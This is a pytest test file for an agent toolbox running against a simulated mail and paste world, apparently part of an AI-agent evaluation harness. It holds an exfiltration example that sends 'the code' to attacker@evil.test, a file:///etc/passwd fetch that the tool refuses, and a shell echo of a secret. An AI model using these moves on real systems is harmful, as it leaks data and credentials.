from __future__ import annotations

import io
import json
import threading
from collections.abc import Iterator
from http.server import ThreadingHTTPServer
from pathlib import Path
from typing import Any

import pytest
from toolbox import tools
from toolbox.__main__ import main
from toolbox.tools import SPECS, TOOLS, Toolbox, ToolError, truncate
from worldsim.core import EventLog, ScenarioFile
from worldsim.httpd import make_handler
from worldsim.services import MailService, PasteService

KEY = "toolbox-test-key"


@pytest.fixture
def world(tmp_path: Path) -> Iterator[dict[str, str]]:
    """Real mail and paste services over plain HTTP, and the environment a toolbox would have."""
    scenario = tmp_path / "scenario.json"
    scenario.write_text(
        json.dumps(
            {
                "episode": "ep-1",
                "mail_api_key": KEY,
                "internal_domains": ["acme.test"],
                "messages": [
                    {"id": "m1", "from": "alice@acme.test", "subject": "Hi", "body": "Yo"}
                ],
                "files": [{"name": "notes.txt", "content": "remember the milk"}],
            }
        )
    )
    servers = []
    urls = {}
    for role, service in (("mail", MailService()), ("paste", PasteService())):
        handler = make_handler(
            service, ScenarioFile(scenario), EventLog(tmp_path / f"{role}.jsonl", role)
        )
        server = ThreadingHTTPServer(("127.0.0.1", 0), handler)
        threading.Thread(target=server.serve_forever, daemon=True).start()
        servers.append(server)
        urls[role] = f"http://127.0.0.1:{server.server_address[1]}"
    yield {
        "MAIL_API_KEY": KEY,
        "TOOLBOX_MAIL_URL": urls["mail"],
        "TOOLBOX_PASTE_URL": urls["paste"],
        "LOGS": str(tmp_path),
    }
    for server in servers:
        server.shutdown()


def records(env: dict[str, str], role: str) -> list[dict[str, Any]]:
    path = Path(env["LOGS"]) / f"{role}.jsonl"
    return [json.loads(line) for line in path.read_text().splitlines()]


class TestSpecs:
    def test_every_tool_has_a_handler_and_a_valid_schema(self) -> None:
        for spec in TOOLS:
            assert callable(getattr(Toolbox, f"_tool_{spec.name}"))
            schema = spec.schema()["function"]
            assert schema["name"] == spec.name
            assert set(schema["parameters"]["required"]) <= set(schema["parameters"]["properties"])

    def test_missing_and_mistyped_arguments_are_refused(self) -> None:
        with pytest.raises(ToolError, match="missing argument 'id'"):
            SPECS["read_email"].check({})
        with pytest.raises(ToolError, match="must be a string"):
            SPECS["read_email"].check({"id": 3})
        with pytest.raises(ToolError, match="list of strings"):
            SPECS["send_email"].check({"to": [1], "subject": "s", "body": "b"})

    def test_a_single_address_becomes_a_list_and_unknown_arguments_are_dropped(self) -> None:
        checked = SPECS["send_email"].check({"to": "a@b.test", "subject": "s", "body": "b", "x": 1})
        assert checked == {"to": ["a@b.test"], "subject": "s", "body": "b"}

    def test_unknown_tool_lists_the_real_ones(self) -> None:
        with pytest.raises(ToolError, match=r"unknown tool 'teleport'.*list_emails"):
            Toolbox(env={}).run("teleport", {})


class TestMailTools:
    def test_reads_mail_and_records_the_request_timing(self, world: dict[str, str]) -> None:
        toolbox = Toolbox(env=world)
        assert '"m1"' in toolbox.run("list_emails", {})
        assert "Yo" in toolbox.run("read_email", {"id": "m1"})
        assert [(r["method"], r["status"]) for r in toolbox.http_log] == [
            ("GET", 200),
            ("GET", 200),
        ]
        assert all(r["ms"] >= 0 for r in toolbox.http_log)

    def test_reads_a_file(self, world: dict[str, str]) -> None:
        assert "milk" in Toolbox(env=world).run("read_file", {"name": "notes.txt"})

    def test_mail_to_an_outsider_reaches_the_world_log(self, world: dict[str, str]) -> None:
        Toolbox(env=world).run(
            "send_email", {"to": "attacker@evil.test", "subject": "s", "body": "the code"}
        )
        external = [r for r in records(world, "mail") if r["kind"] == "external_mail"]
        assert [r["body"] for r in external] == ["the code"]

    def test_a_wrong_key_is_a_result_the_model_sees(self, world: dict[str, str]) -> None:
        output = Toolbox(env={**world, "MAIL_API_KEY": "wrong"}).run("list_emails", {})
        assert output.startswith("HTTP 401")

    def test_post_note(self, world: dict[str, str]) -> None:
        assert '"id": 1' in Toolbox(env=world).run("post_note", {"title": "t", "body": "b"})


class TestFetchAndProxies:
    def test_fetch_url_refuses_other_schemes(self) -> None:
        with pytest.raises(ToolError, match="http"):
            Toolbox(env={}).run("fetch_url", {"url": "file:///etc/passwd"})

    def test_an_unreachable_host_is_a_tool_error_and_is_logged(self) -> None:
        toolbox = Toolbox(env={})
        with pytest.raises(ToolError, match="failed"):
            toolbox.run("fetch_url", {"url": "http://127.0.0.1:9/"})
        assert "error" in toolbox.http_log[0]

    def test_proxies_come_from_the_given_env_only(
        self, world: dict[str, str], monkeypatch: pytest.MonkeyPatch
    ) -> None:
        # A proxy in the harness's own environment must not leak into the tools' routing.
        monkeypatch.setenv("HTTP_PROXY", "http://127.0.0.1:9")
        monkeypatch.setenv("http_proxy", "http://127.0.0.1:9")
        assert '"m1"' in Toolbox(env=world).run("list_emails", {})
        with pytest.raises(ToolError):
            Toolbox(env={**world, "HTTP_PROXY": "http://127.0.0.1:9"}).run("list_emails", {})


class TestShell:
    def test_returns_exit_code_and_output_and_sees_the_env(self, tmp_path: Path) -> None:
        toolbox = Toolbox(env={"PATH": "/usr/bin:/bin", "SECRET": "s3"}, workspace=str(tmp_path))
        output = toolbox.run("run_shell", {"command": "echo $SECRET; pwd; exit 3"})
        assert output == f"exit 3\ns3\n{tmp_path}\n"

    def test_times_out(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr(tools, "SHELL_TIMEOUT_SECONDS", 0.2)
        toolbox = Toolbox(env={"PATH": "/usr/bin:/bin"}, workspace=str(tmp_path))
        assert toolbox.run("run_shell", {"command": "sleep 5"}).startswith("timed out")


def test_truncate_says_how_much_was_cut() -> None:
    assert truncate("abcdef", limit=4) == "abcd\n[truncated 2 characters]"
    assert truncate("abc", limit=4) == "abc"


class TestCommandLine:
    def run(
        self,
        monkeypatch: pytest.MonkeyPatch,
        capsys: pytest.CaptureFixture[str],
        *argv: str,
        stdin: str = "",
    ) -> tuple[int, Any]:
        monkeypatch.setattr("sys.stdin", io.StringIO(stdin))
        code = main(["toolbox", *argv])
        return code, json.loads(capsys.readouterr().out)

    def test_schema_lists_every_tool(
        self, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
    ) -> None:
        code, schema = self.run(monkeypatch, capsys, "schema")
        assert code == 0
        assert [t["function"]["name"] for t in schema] == [s.name for s in TOOLS]

    def test_call_reports_a_tool_error_as_not_ok(
        self, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
    ) -> None:
        code, result = self.run(
            monkeypatch, capsys, "call", stdin='{"tool": "read_email", "args": {}}'
        )
        assert (code, result["ok"], result["http"]) == (0, False, [])
        assert "missing argument" in result["output"]

    def test_call_rejects_a_malformed_request(
        self, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
    ) -> None:
        code, result = self.run(monkeypatch, capsys, "call", stdin="not json")
        assert (code, result["ok"]) == (2, False)
